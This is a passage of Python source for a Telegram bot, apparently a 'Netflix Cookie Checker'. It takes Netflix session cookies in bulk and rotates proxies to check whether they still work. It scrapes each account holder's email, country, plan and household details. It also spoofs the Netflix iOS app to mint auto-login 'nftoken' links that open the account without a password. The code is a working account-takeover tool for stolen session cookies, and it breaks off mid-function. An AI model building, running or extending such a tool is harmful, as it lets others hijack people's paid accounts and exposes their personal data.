#!/usr/bin/env python3
"""
Netflix Cookie Checker Telegram Bot
python-telegram-bot v13 + Python 3.7
"""

from __future__ import print_function

import hashlib
import html as html_mod
import json
import re
import os
import io
import sys
import time
import threading
import zipfile
from datetime import datetime, timezone
import urllib.parse
from threading import Lock
from urllib.parse import urlparse, unquote

import requests
import urllib3
from urllib3.exceptions import InsecureRequestWarning
urllib3.disable_warnings(InsecureRequestWarning)
from bs4 import BeautifulSoup
from http.client import RemoteDisconnected
from requests.exceptions import ConnectionError, RequestException
from telegram import InlineKeyboardMarkup, InlineKeyboardButton
from telegram.ext import (
    Updater, CommandHandler, MessageHandler, Filters, CallbackQueryHandler
)
from telegram.error import (
    NetworkError, TimedOut, RetryAfter, Unauthorized, BadRequest, TelegramError,
)
from pymongo import MongoClient, ReturnDocument
from pymongo.errors import PyMongoError

import ui

# ─────────────────────────────────────────────────────────────
# CONFIG
# ─────────────────────────────────────────────────────────────

NFT_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFT_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}
NFT_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}

def _load_dotenv(path=None):
    if path is None:
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".env")
    if not os.path.isfile(path):
        return False
    try:
        with open(path, "r", encoding="utf-8") as fh:
            for raw in fh:
                line = raw.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                if line.lower().startswith("export "):
                    line = line[7:].strip()
                key, val = line.split("=", 1)
                key = key.strip()
                val = val.strip()
                if len(val) >= 2 and ((val[0] == val[-1] == '"') or (val[0] == val[-1] == "'")):
                    val = val[1:-1]
                if key and key not in os.environ:
                    os.environ[key] = val
        return True
    except Exception as exc:
        print("[!] .env read failed: {}".format(exc))
        return False


_ENV_LOADED = _load_dotenv()

BOT_TOKEN = os.environ.get("BOT_TOKEN", "").strip()
ADMIN_IDS = [int(x) for x in os.environ.get("ADMIN_IDS", "").split(",") if x.strip()]
MONGO_URI = os.environ.get("MONGO_URI", "").strip()
MONGO_DB = os.environ.get("MONGO_DB", "netflix_bot").strip()
USER_MODE = {}
BULK_LOCK = threading.Lock()
BULK_JOBS = {}
BULK_CANCEL_USERS = set()
BULK_JOB_SEQ = 0
MAX_PARALLEL_BULKS = 1
BULK_QUEUE = []

PARSE_HTML = "HTML"


_FLOOD_LOCK = threading.Lock()
_LAST_EDIT_TS = {}
_MIN_EDIT_INTERVAL = 3.0
FLOOD_HARD_CAP = 180
_FLOOD_BAN_UNTIL = 0.0


class FloodBan(Exception):
    def __init__(self, retry_after, label="tg"):
        self.retry_after = float(retry_after or 0)
        self.label = label
        super(FloodBan, self).__init__(
            "FloodBan {}s from {}".format(int(self.retry_after), label)
        )

def _safe_print(msg):
    try:
        print(msg)
    except Exception:
        try:
            sys.stdout.write(str(msg).encode("ascii", "replace").decode("ascii") + "\n")
            sys.stdout.flush()
        except Exception:
            pass

def _flood_ban_active():
    with _FLOOD_LOCK:
        return time.monotonic() < _FLOOD_BAN_UNTIL

def _arm_flood_ban(wait):
    global _FLOOD_BAN_UNTIL
    until = time.monotonic() + float(wait)
    with _FLOOD_LOCK:
        if until > _FLOOD_BAN_UNTIL:
            _FLOOD_BAN_UNTIL = until

def _sleep_retry_after(exc, label="tg"):
    try:
        wait = float(getattr(exc, "retry_after", 0) or 0)
    except Exception:
        wait = 0.0
    if wait <= 0:
        return False
    if wait > FLOOD_HARD_CAP:
        _arm_flood_ban(wait)
        hours = wait / 3600.0
        _safe_print("[!] {} FLOOD BAN: Telegram asked {:.0f}s (~{:.1f}h). Stopping sends until timer expires.".format(label, wait, hours))
        raise FloodBan(wait, label)
    _safe_print("[!] {} flood: sleep {:.1f}s (full wait)".format(label, wait))
    time.sleep(wait)
    return True

def _throttle_edit(chat_id, message_id):
    key = (int(chat_id), int(message_id))
    now = time.monotonic()
    with _FLOOD_LOCK:
        if len(_LAST_EDIT_TS) > 500:
            cutoff = now - 300
            stale = [k for k, ts in _LAST_EDIT_TS.items() if ts < cutoff]
            for k in stale:
                _LAST_EDIT_TS.pop(k, None)
        last = _LAST_EDIT_TS.get(key, 0.0)
        gap = _MIN_EDIT_INTERVAL - (now - last)
        if gap > 0:
            time.sleep(gap)
            now = time.monotonic()
        _LAST_EDIT_TS[key] = now

def _guard_flood():
    if _flood_ban_active():
        with _FLOOD_LOCK:
            left = max(0.0, _FLOOD_BAN_UNTIL - time.monotonic())
        raise FloodBan(left, "active_ban")

def tg_send(bot, chat_id, text, **kwargs):
    kwargs.setdefault("parse_mode", PARSE_HTML)
    kwargs.setdefault("disable_web_page_preview", True)
    _guard_flood()
    for attempt in range(3):
        try:
            return bot.send_message(chat_id=chat_id, text=text, **kwargs)
        except RetryAfter as exc:
            _sleep_retry_after(exc, "tg_send")
        except FloodBan:
            raise
        except (NetworkError, TimedOut):
            if attempt >= 2:
                raise
            time.sleep(1.5 * (attempt + 1))
    return None

def tg_reply(update, text, **kwargs):
    kwargs.setdefault("parse_mode", PARSE_HTML)
    kwargs.setdefault("disable_web_page_preview", True)
    _guard_flood()
    for attempt in range(3):
        try:
            return update.message.reply_text(text, **kwargs)
        except RetryAfter as exc:
            _sleep_retry_after(exc, "tg_reply")
        except FloodBan:
            raise
        except (NetworkError, TimedOut):
            if attempt >= 2:
                raise
            time.sleep(1.5 * (attempt + 1))
    return None

def tg_edit(msg, text, **kwargs):
    kwargs.setdefault("parse_mode", PARSE_HTML)
    kwargs.setdefault("disable_web_page_preview", True)
    _guard_flood()
    chat_id = getattr(msg, "chat_id", None) or getattr(getattr(msg, "chat", None), "id", None)
    message_id = getattr(msg, "message_id", None)
    if chat_id is not None and message_id is not None:
        _throttle_edit(chat_id, message_id)
    for attempt in range(3):
        try:
            return msg.edit_text(text, **kwargs)
        except RetryAfter as exc:
            _sleep_retry_after(exc, "tg_edit")
        except FloodBan:
            raise
        except (NetworkError, TimedOut):
            if attempt >= 2:
                raise
            time.sleep(1.5 * (attempt + 1))
        except BadRequest as exc:
            low = str(exc).lower()
            if "message is not modified" in low or "message to edit not found" in low:
                return None
            raise
    return None

def tg_send_document(bot, chat_id, document, caption=None, **kwargs):
    _guard_flood()
    for attempt in range(3):
        try:
            return bot.send_document(chat_id=chat_id, document=document, caption=caption, **kwargs)
        except RetryAfter as exc:
            _sleep_retry_after(exc, "tg_send_document")
        except FloodBan:
            raise
        except (NetworkError, TimedOut):
            if attempt >= 2:
                raise
            time.sleep(2.0 * (attempt + 1))
    return None


_CREDITS_LOCK = threading.Lock()
_MONGO_CLIENT = None
_CREDITS_COL = None
_USERS_COL = None
_ACTIVITY_COL = None

MAX_RETRIES = 3
REQUEST_TIMEOUT = 20

PROXY_LIST = []
PROXY_TYPE = "http"

LOCK = Lock()
PROXY_INDEX = 0
VALID_PROXIES = []
SEEN_FINGERPRINTS = set()

def unquote_cookie(value):
    if not value:
        return value
    try:
        return unquote(value)
    except Exception:
        return value

def decode_hex_escapes(value):
    if not value:
        return value
    value = re.sub(r"\\x([0-9A-Fa-f]{2})", lambda m: chr(int(m.group(1), 16)), value)
    value = re.sub(r"\\u([0-9A-Fa-f]{4})", lambda m: chr(int(m.group(1), 16)), value)
    return value

def _sanitize_error(msg, max_len=200):
    if not msg:
        return ""
    s = str(msg)
    s = re.sub(r"://[^@\s]+@", "://***@", s)
    s = re.sub(r"(NetflixId|SecureNetflixId|nfvdid)=[^\s;,\"']+", r"\1=***", s)
    s = re.sub(r"\b[A-Za-z0-9_\-]{40,}\b", "***", s)
    return s[:max_len]

def extract_info(response_text):
    patterns = {
        "localizedPlanName": (
            r'"localizedPlanName"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"'
        ),
        "planName": r'"(?:planName|membershipPlan|currentPlan)"\s*:\s*"([^"]+)"',
        "emailAddress": r'"emailAddress"\s*:\s*"([^"]+)"',
        "countryOfSignup": r'"countryOfSignup"\s*:\s*"([^"]+)"',
        "memberSince": r'"memberSince"\s*:\s*"([^"]+)"',
        "profileName": r'"profileName"\s*:\s*"([^"]+)"',
        "firstName": r'"firstName"\s*:\s*"([^"]+)"',
    }
    result = {}
    for key, pattern in patterns.items():
        match = re.search(pattern, response_text)
        result[key] = decode_hex_escapes(match.group(1)) if match else None
    if not result.get("localizedPlanName") and result.get("planName"):
        result["localizedPlanName"] = result["planName"]
    return result

def cookie_fingerprint(cookies):
    parts = []
    for cookie in cookies:
        if not isinstance(cookie, dict) or "name" not in cookie or "value" not in cookie:
            continue
        parts.append("{}\t{}\t{}\t{}".format(
            str(cookie.get("domain", "")).lower(), str(cookie.get("path", "")),
            str(cookie.get("name", "")), str(cookie.get("value", "")),
        ))
    if not parts:
        return ""
    return hashlib.sha256("\n".join(sorted(parts)).encode("utf-8")).hexdigest()

def is_netflix_account_url(url):
    p = urlparse(url)
    return p.netloc.lower().endswith("netflix.com") and p.path.rstrip("/").lower() == "/account"

def is_netflix_login_url(url):
    p = urlparse(url)
    return p.netloc.lower().endswith("netflix.com") and p.path.rstrip("/").lower().endswith("/login")

def is_netflix_browse_url(url):
    p = urlparse(url)
    return p.netloc.lower().endswith("netflix.com") and p.path.rstrip("/").lower().startswith("/browse")

def parse_proxy_line(line, proxy_type):
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    if "@" in line:
        return "{}://{}".format(proxy_type, line)
    parts = line.split(":")
    if len(parts) == 2:
        return "{}://{}:{}".format(proxy_type, parts[0], parts[1])
    if len(parts) == 4:
        host, port, user, passwd = parts
        return "{}://{}:{}@{}:{}".format(proxy_type, user, passwd, host, port)
    return None

def get_next_proxy():
    global PROXY_INDEX
    if not VALID_PROXIES:
        return None
    with LOCK:
        proxy = VALID_PROXIES[PROXY_INDEX % len(VALID_PROXIES)]
        PROXY_INDEX += 1
    return proxy

def _cookie_obj(name, value):
    return {
        "domain": ".netflix.com", "flag": "TRUE", "path": "/", "secure": True,
        "expiration": "0", "name": name, "value": value.strip().strip('"').strip("'"),
    }

def _extract_named_cookies(text):
    header_cookies = []
    flat = text.replace("\r", "\n")
    for name in ("NetflixId", "SecureNetflixId", "nfvdid"):
        pattern = r"(?:^|[;\s\n•\-\*])" + name + r"=([^\s;\n\r]+)"
        m = re.search(pattern, flat, flags=re.IGNORECASE)
        if m:
            val = m.group(1).strip().strip('"').strip("'")
            val = val.rstrip(".,)|\u2013\u2014")
            if val:
                header_cookies.append(_cookie_obj(name, val))
    fixed = []
    for c in header_cookies:
        n = c["name"]
        if n.lower() == "netflixid":
            c["name"] = "NetflixId"
        elif n.lower() == "securenetflixid":
            c["name"] = "SecureNetflixId"
        elif n.lower() == "nfvdid":
            c["name"] = "nfvdid"
        fixed.append(c)
    return fixed

def load_cookies(data):
    if isinstance(data, (bytes, bytearray)):
        text = data.decode("utf-8", errors="ignore")
    else:
        text = str(data)
    text = text.strip()

    try:
        cookies = json.loads(text)
        if isinstance(cookies, list):
            return cookies
        if isinstance(cookies, dict) and "cookies" in cookies:
            return cookies["cookies"]
    except Exception:
        pass

    flat = text.replace("\r", "\n")
    header_cookies = _extract_named_cookies(flat)
    if header_cookies and any(c["name"] == "NetflixId" for c in header_cookies):
        return header_cookies

    cookies = []
    for line in flat.splitlines():
        line = str(line).strip()
        if not line or line.startswith("#"):
            continue
        if " |" in line:
            line = line.split(" |")[0].strip()
        line2 = re.sub(r"^(?:[•\-\*]?\s*)?(?:Cookie|Netflix\s*Cookie)\s*:\s*", "", line, flags=re.IGNORECASE).strip()
        if re.match(r"^(NetflixId|SecureNetflixId|nfvdid)=", line2, flags=re.IGNORECASE):
            name, value = line2.split("=", 1)
            name = name.strip()
            if name.lower() == "netflixid":
                name = "NetflixId"
            elif name.lower() == "securenetflixid":
                name = "SecureNetflixId"
            cookies.append(_cookie_obj(name, value))
            continue
        if "\t" in line:
            fields = line.split("\t")
        else:
            parts = line.split()
            if len(parts) >= 7:
                fields = parts[:6] + [" ".join(parts[6:])]
            else:
                fields = parts
        if len(fields) >= 7:
            cookies.append({
                "domain": fields[0].replace("www", ""), "flag": fields[1], "path": fields[2],
                "secure": str(fields[3]).upper() == "TRUE", "expiration": fields[4],
                "name": fields[5], "value": fields[6],
            })
    return cookies if cookies else None

def cookie_header(cookies, decode):
    wanted = {}
    for cookie in cookies:
        name = cookie.get("name")
        value = cookie.get("value")
        if name in ("NetflixId", "SecureNetflixId") and value:
            wanted[name] = unquote_cookie(value) if decode else value
    if "NetflixId" not in wanted:
        return None
    return "; ".join("{}={}".format(name, wanted[name]) for name in ("NetflixId", "SecureNetflixId") if name in wanted)

def _token_from_payload(data):
    if not isinstance(data, dict):
        return None
    node = (data.get("data") or {}).get("createAutoLoginToken")
    if isinstance(node, str) and node and not node.startswith("v%3D") and not node.startswith("v=3"):
        return node
    if isinstance(node, dict):
        for key in ("token", "value", "nftoken"):
            val = node.get(key)
            if isinstance(val, str) and val and not val.startswith("v%3D") and not val.startswith("v=3"):
                return val
    ios = (((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {}
    if isinstance(ios, dict):
        val = ios.get("token")
        if isinstance(val, str) and val and not val.startswith("v%3D") and not val.startswith("v=3"):
            return val
    return None

IOS_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
IOS_QUERY_PARAMS = dict(NFT_QUERY_PARAMS)
IOS_HEADERS = dict(NFT_HEADERS)

def cookies_to_netscape(cookies):
    lines = ["# Netscape HTTP Cookie File"]
    for c in cookies or []:
        name = str(c.get("name") or "")
        value = str(c.get("value") or "")
        if not name:
            continue
        domain = str(c.get("domain") or ".netflix.com")
        if not domain.startswith("."):
            domain = "." + domain.lstrip(".")
        path_v = str(c.get("path") or "/")
        secure = "TRUE" if c.get("secure") else "FALSE"
        exp = str(c.get("expiration") or "0")
        lines.append("\t".join([domain, "TRUE", path_v, secure, exp, name, value]))
    return "\n".join(lines) + "\n"

def _cookie_value(cookies, name):
    for c in cookies or []:
        if str(c.get("name") or "") == name:
            return str(c.get("value") or "")
    return ""

def _build_nft_cookie_header(netflix_id, secure_id=None, nfvdid=None):
    parts = []
    if netflix_id:
        parts.append("NetflixId=" + netflix_id)
    if secure_id:
        parts.append("SecureNetflixId=" + secure_id)
    if nfvdid:
        parts.append("nfvdid=" + nfvdid)
    return "; ".join(parts)

def _extract_token_from_nft_json(data):
    if not isinstance(data, dict):
        return None
    token_data = (((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {}
    if isinstance(token_data, dict):
        tok = token_data.get("token")
        if isinstance(tok, str) and tok.strip():
            return tok.strip().replace("\\/", "/")
    tok = _token_from_payload(data)
    if isinstance(tok, str) and tok.strip():
        return tok.strip().replace("\\/", "/")
    try:
        blob = json.dumps(data)
    except Exception:
        blob = str(data)
    m = re.search(r'"token"\s*:\s*"([^"]{20,})"', blob)
    if m:
        cand = m.group(1).strip().replace("\\/", "/")
        if not cand.startswith("v%3D") and not cand.startswith("v=3"):
            return cand
    return None

def mint_nftoken(cookies, proxies=None):
    netflix_id = _cookie_value(cookies, "NetflixId")
    secure_id = _cookie_value(cookies, "SecureNetflixId")
    nfvdid = _cookie_value(cookies, "nfvdid")
    if not netflix_id:
        raise ValueError("Missing required cookies for NFToken")
    id_variants = []
    for candidate in (netflix_id, urllib.parse.unquote(netflix_id)):
        if candidate and candidate not in id_variants:
            id_variants.append(candidate)
    secure_variants = [None]
    if secure_id:
        for candidate in (secure_id, urllib.parse.unquote(secure_id)):
            if candidate and candidate not in secure_variants:
                secure_variants.append(candidate)
    last = "Token missing in response"
    for attempt in range(3):
        for nid in id_variants:
            for sec in secure_variants:
                cookie_hdr = _build_nft_cookie_header(nid, sec, nfvdid or None)
                for hdrs_base in (NFT_HEADERS, IOS_HEADERS):
                    hdrs = dict(hdrs_base)
                    hdrs["Cookie"] = cookie_hdr
                    try:
                        response = requests.get(
                            NFT_API_URL, params=NFT_QUERY_PARAMS, headers=hdrs,
                            timeout=REQUEST_TIMEOUT, verify=False, proxies=proxies,
                        )
                        code = response.status_code
                        if code == 200:
                            try:
                                data = response.json()
                            except Exception as exc:
                                last = "NFToken JSON parse: {}".format(exc)
                                continue
                            token = _extract_token_from_nft_json(data)
                            if token:
                                return token
                            last = "Token missing in response"
                            continue
                        if code in (429, 500, 502, 503, 504):
                            last = "NFToken API status {}".format(code)
                            time.sleep(0.6 + 0.4 * attempt)
                            continue
                        last = "NFToken API status {}".format(code)
                    except Exception as exc:
                        last = str(exc)
                        time.sleep(0.4)
                        continue
        if attempt + 1 < 3:
            time.sleep(1.0 + attempt)
    raise ValueError(last)

def verify_nftoken_login(token, proxies=None):
    if not token:
        return False, "no token"
    url = "https://netflix.com/?nftoken=" + token
    try:
        session = requests.Session()
        response = session.get(
            url,
            headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36", "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"},
            timeout=REQUEST_TIMEOUT, verify=False, allow_redirects=True, proxies=proxies,
        )
        has_nf = any(c.name == "NetflixId" for c in session.cookies)
        final = response.url or ""
        return has_nf and "/login" not in final.lower(), final[:80]
    except Exception as exc:
        return False, str(exc)

def _first_str(text, patterns):
    for pat in patterns:
        m = re.search(pat, text, re.I)
        if m:
            return m.group(1).strip()
    return None

def _first_bool(text, patterns):
    for pat in patterns:
        m = re.search(pat, text, re.I)
        if m:
            val = m.group(1).strip().lower()
            if val in ("true", "1", "yes"):
                return True
            if val in ("false", "0", "no"):
                return False
    return None


def check_single_cookie(cookies):
    session = requests.Session()
    session.trust_env = False
    session.headers.update({
        "Accept-Encoding": "identity",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    })
    for cookie in cookies:
        try:
            name = cookie.get("name")
            value = cookie.get("value")
            if name and value:
                try:
                    val = unquote_cookie(value).encode("latin-1", errors="ignore").decode("latin-1")
                    name_s = str(name).encode("latin-1", errors="ignore").decode("latin-1")
                    if name_s and val:
                        session.cookies.set(name_s, val, domain=".netflix.com")
                except Exception:
                    pass
        except Exception:
            pass

    proxy = get_next_proxy()
    if proxy:
        session.proxies.update({"http": proxy, "https": proxy})

    for attempt in range(MAX_RETRIES):
        try:
            request_proxies = dict(session.proxies) if VALID_PROXIES else None

            account_resp = session.get("https://www.netflix.com/YourAccount", timeout=REQUEST_TIMEOUT, allow_redirects=True, proxies=request_proxies)
            account_resp.raise_for_status()
            if not is_netflix_account_url(account_resp.url):
                reason = "redirected to login" if is_netflix_login_url(account_resp.url) else "ended at {}".format(account_resp.url)
                return {"status": "expired", "message": reason}

            browse_resp = session.get("https://www.netflix.com/browse", timeout=REQUEST_TIMEOUT, allow_redirects=True, proxies=request_proxies)
            browse_resp.raise_for_status()
            if not is_netflix_browse_url(browse_resp.url):
                return {"status": "expired", "message": "browse redirected"}

            text = account_resp.text
            info = extract_info(text)

            membership = "UNKNOWN"
            status_match = re.search(r'"(?:membershipStatus|currentMembershipStatus)"\s*:\s*"([A-Z_]+)"', text)
            if status_match:
                membership = status_match.group(1)

            plan = info.get("localizedPlanName") or "Unknown"
            email = info.get("emailAddress") or "Unknown"
            country = info.get("countryOfSignup") or "Unknown"
            member_since = info.get("memberSince") or "Unknown"
            name = info.get("profileName") or info.get("firstName") or "Unknown"
            page = text + "\n" + (browse_resp.text or "")

            video_quality = _first_str(page, [
                r'videoQuality"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"',
                r'"(?:videoQuality|maxVideoQuality|videoQualityLabel|videoQualityName)"\s*:\s*"([^"]+)"',
                r'"maxVideoResolution"\s*:\s*"([^"]+)"', r'"quality"\s*:\s*"((?:UHD|HD|SD|HD720p|HD1080p|4K)[^"]*)"',
            ]) or "Unknown"
            max_streams = _first_str(page, [
                r'maxStreams"\s*:\s*\{\s*"fieldType"\s*:\s*"Numeric"\s*,\s*"value"\s*:\s*([^,}]+)',
                r'"(?:maxStreams|streamLimit|streams|concurrentStreams)"\s*:\s*"?(\d+)"?',
                r'"numberOfStreams"\s*:\s*"?(\d+)"?',
            ]) or "?"
            plan_l = (plan or "").lower()
            if max_streams == "?":
                if "premium" in plan_l or "premium" in page.lower()[:5000]: max_streams = "4"
                elif "standard" in plan_l: max_streams = "2"
                elif "basic" in plan_l or "mobile" in plan_l or "ads" in plan_l: max_streams = "1"
            if video_quality == "Unknown":
                if "premium" in plan_l or "uhd" in plan_l or "4k" in plan_l: video_quality = "UHD"
                elif "standard" in plan_l: video_quality = "HD"
                elif "mobile" in plan_l: video_quality = "SD"
                elif "basic" in plan_l: video_quality = "HD720p"

            profile_names = []
            for pat in (
                r'"profileName"\s*:\s*"([^"]+)"', r'"profileName"\s*:\s*\{\s*"fieldType"\s*:\s*"String"\s*,\s*"value"\s*:\s*"([^"]+)"',
                r'"__typename"\s*:\s*"Profile"[^}]{0,600}"name"\s*:\s*"([^"]+)"',
            ):
                for found in re.findall(pat, page):
                    if found and found not in profile_names: profile_names.append(found)
            for m in re.finditer(r'"__typename"\s*:\s*"Profile"', page):
                snippet = page[m.start(): m.start() + 2000]
                nm = re.search(r'"(?:name|profileName)"\s*:\s*"([^"]+)"', snippet)
                if nm and nm.group(1) not in profile_names: profile_names.append(nm.group(1))
            profiles = str(len(profile_names)) if profile_names else "?"

            household_active = _first_bool(page, [r'"isHouseholdActive"\s*:\s*(true|false)', r'"householdActive"\s*:\s*(true|false)', r'"isInHousehold"\s*:\s*(true|false)', r'"household"\s*:\s*\{[^}]{0,300}"isActive"\s*:\s*(true|false)', r'"isHouseholdVerified"\s*:\s*(true|false)'])
            playback_allowed = _first_bool(page, [r'"playbackAllowed"\s*:\s*(true|false)', r'"isPlaybackEnabled"\s*:\s*(true|false)', r'"canPlay"\s*:\s*(true|false)', r'"isStreamingEnabled"\s*:\s*(true|false)', r'"playbackEnabled"\s*:\s*(true|false)', r'"canStream"\s*:\s*(true|false)'])
            has_service = _first_bool(page, [r'"hasService"\s*:\s*(true|false)', r'"isSubscriber"\s*:\s*(true|false)', r'"hasActiveSubscription"\s*:\s*(true|false)', r'"subscriptionActive"\s*:\s*(true|false)', r'"isActiveSubscriber"\s*:\s*(true|false)'])
            if has_service is None and membership == "CURRENT_MEMBER":
                has_service = True
            paused = _first_bool(page, [r'"isPaused"\s*:\s*(true|false)', r'"paused"\s*:\s*(true|false)', r'"membershipPaused"\s*:\s*(true|false)', r'"isMembershipPaused"\s*:\s*(true|false)'])
            pending_pause = _first_bool(page, [r'"pendingPause"\s*:\s*(true|false)', r'"isPendingPause"\s*:\s*(true|false)', r'"pausePending"\s*:\s*(true|false)', r'"hasPendingPause"\s*:\s*(true|false)'])
            on_hold = _first_bool(page, [r'"holdStatus"\s*:\s*(true|false)', r'"isUserOnHold"\s*:\s*(true|false)', r'"isOnHold"\s*:\s*(true|false)', r'"pastDue"\s*:\s*(true|false)', r'"isPastDue"\s*:\s*(true|false)', r'"onHold"\s*:\s*(true|false)'])
            account_owner = _first_bool(page, [r'"isAccountOwner"\s*:\s*(true|false)', r'"accountOwner"\s*:\s*(true|false)', r'"isPrimary"\s*:\s*(true|false)', r'"isPrimaryProfile"\s*:\s*(true|false)'])
            ads_plan = _first_bool(page, [r'"isAdsPlan"\s*:\s*(true|false)', r'"hasAds"\s*:\s*(true|false)', r'"adsPlan"\s*:\s*(true|false)', r'"withAds"\s*:\s*(true|false)', r'"planHasAds"\s*:\s*(true|false)', r'"isAdSupported"\s*:\s*(true|false)', r'"adSupported"\s*:\s*(true|false)'])
            free_trial = _first_bool(page, [r'"isFreeTrial"\s*:\s*(true|false)', r'"freeTrial"\s*:\s*(true|false)', r'"inFreeTrial"\s*:\s*(true|false)', r'"isTrial"\s*:\s*(true|false)', r'"trialActive"\s*:\s*(true|false)'])
            partner_billed = _first_bool(page, [r'"isPartnerBilled"\s*:\s*(true|false)', r'"partnerBilled"\s*:\s*(true|false)', r'"isPartner"\s*:\s*(true|false)'])
            password_status = _first_str(page, [r'"passwordStatus"\s*:\s*"([^"]+)"', r'"passwordState"\s*:\s*"([^"]+)"', r'"credentialStatus"\s*:\s*"([^"]+)"'])
            credits_remaining = _first_str(page, [r'"creditsRemaining"\s*:\s*"?(\d+)"?', r'"giftCreditBalance"\s*:\s*"?(\d+)"?', r'"creditBalance"\s*:\s*"?(\d+)"?'])

            combined_page = page
            em_page = ""
            try:
                em_resp = session.get("https://www.netflix.com/accountowner/addextramember", allow_redirects=True, timeout=REQUEST_TIMEOUT, proxies=request_proxies)
                if em_resp.status_code in (200, 302) and not is_netflix_login_url(em_resp.url or ""):
                    em_page = em_resp.text or ""
                    combined_page = page + "\n" + em_page
            except Exception:
                pass
            for em_url in ("https://www.netflix.com/ManageExtraMembers", "https://www.netflix.com/account/membership", "https://www.netflix.com/account/membership/extra-members", "https://www.netflix.com/accountowner/addextramember"):
                try:
                    mem_resp = session.get(em_url, allow_redirects=True, timeout=REQUEST_TIMEOUT, proxies=request_proxies)
                    if mem_resp.status_code in (200, 302) and not is_netflix_login_url(mem_resp.url or ""):
                        combined_page = combined_page + "\n" + (mem_resp.text or "")
                except Exception:
                    pass

            def _wrapped_num(text, keys):
                pats = []
                for key in keys:
                    pats.append(r'"' + key + r'"\s*:\s*\{[^{}]{0,220}"value"\s*:\s*"?(-?\d+)"?')
                    pats.append(r'"' + key + r'"\s*:\s*"?(-?\d+)"?')
                    pats.append(r'"' + key + r'"\s*:\s*\{\s*"value"\s*:\s*(-?\d+)')
                return _first_str(text, pats)

            def _wrapped_bool(text, keys):
                pats = []
                for key in keys:
                    pats.append(r'"' + key + r'"\s*:\s*\{[^{}]{0,220}"value"\s*:\s*(true|false)')
                    pats.append(r'"' + key + r'"\s*:\s*(true|false)')
                return _first_bool(text, pats)

            def _scan_any_int(text, key_regex):
                m = re.search(key_regex + r"[^0-9\-]{0,40}(-?\d{1,2})\b", text, flags=re.I | re.S)
                if m: return m.group(1)
                m = re.search(r"(-?\d{1,2})\s*[^0-9\-]{0,20}" + key_regex, text, flags=re.I | re.S)
                if m: return m.group(1)
                return None

